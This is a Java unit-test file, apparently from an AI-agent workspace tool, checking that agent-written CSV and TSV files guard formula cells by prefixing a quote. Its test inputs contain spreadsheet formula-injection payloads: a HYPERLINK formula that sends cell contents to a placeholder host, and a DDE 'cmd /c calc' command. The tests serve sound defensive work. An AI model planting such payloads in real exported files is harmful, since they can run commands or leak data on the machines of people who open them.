package com.daquv.quvi.service.workspace;

import static org.assertj.core.api.Assertions.assertThat;

import java.nio.charset.StandardCharsets;

import org.junit.jupiter.api.Test;

import com.daquv.quvi.agent.common.tool.workspace.WriteFileHandler;

/**
 * Purpose: invariant — WriteFile 이 쓰는 csv·tsv 는 DB 글자가 담겼을 수 있는 칸을 표 내보내기와 같은 규칙으로 막는다:
 *          수식으로 읽히는 칸은 앞에 {@code '} 를 붙이고, 숫자와 걸리지 않은 파일은 agent 가 쓴 그대로 둔다.
 */
class WriteFileCsvFormulaTest {

    private static final String BOM = "﻿";

    private static String csv(String ext, String content) {
        return new String(WriteFileHandler.textBytes(ext, content), StandardCharsets.UTF_8);
    }

    @Test
    void aFormulaCellGetsALeadingQuoteAndANumberDoesNot() {
        String out = csv("csv", "name,note\n\"=HYPERLINK(\"\"http://h/\"\"&A1,\"\"open\"\")\",-10\n+1+1,@SUM(A1)\n\"=cmd|' /c calc'!A0\",ok\n");

        assertThat(out).isEqualTo(BOM
                + "name,note\r\n"
                + "\"'=HYPERLINK(\"\"http://h/\"\"&A1,\"\"open\"\")\",-10\r\n"
                + "'+1+1,'@SUM(A1)\r\n"
                + "'=cmd|' /c calc'!A0,ok\r\n");
    }

    @Test
    void aTabOrCarriageReturnLeadIsGuardedInQuotedCells() {
        assertThat(csv("csv", "a\n\"\t=1\"\n\"\r=1\"\n")).isEqualTo(BOM + "a\r\n'\t=1\r\n\"'\r=1\"\r\n");
    }

    @Test
    void tsvCellsAreSplitOnTabs() {
        assertThat(csv("tsv", "a\tb\n=1+1\tx,y\n")).isEqualTo(BOM + "a\tb\r\n'=1+1\tx,y\r\n");
    }

    @Test
    void aFileWithNothingToGuardIsKeptByteForByte() {
        String content = "a,b\n1,\"x\ny\"\n-5,가\n";

        assertThat(csv("csv", content)).isEqualTo(BOM + content);
    }

    @Test
    void anExistingBomIsNotDoubledAndStillGuarded() {
        assertThat(csv("csv", BOM + "a\n=1\n")).isEqualTo(BOM + "a\r\n'=1\r\n");
    }

    @Test
    void aCellGuardedEarlierIsNotGuardedAgainWhenTheFileIsEdited() {
        String once = csv("csv", "a\n=1+1\n");

        assertThat(csv("csv", once)).isEqualTo(once);
    }

    @Test
    void otherTextFilesAreNotTouched() {
        assertThat(csv("md", "=1+1\n")).isEqualTo("=1+1\n");
    }
}
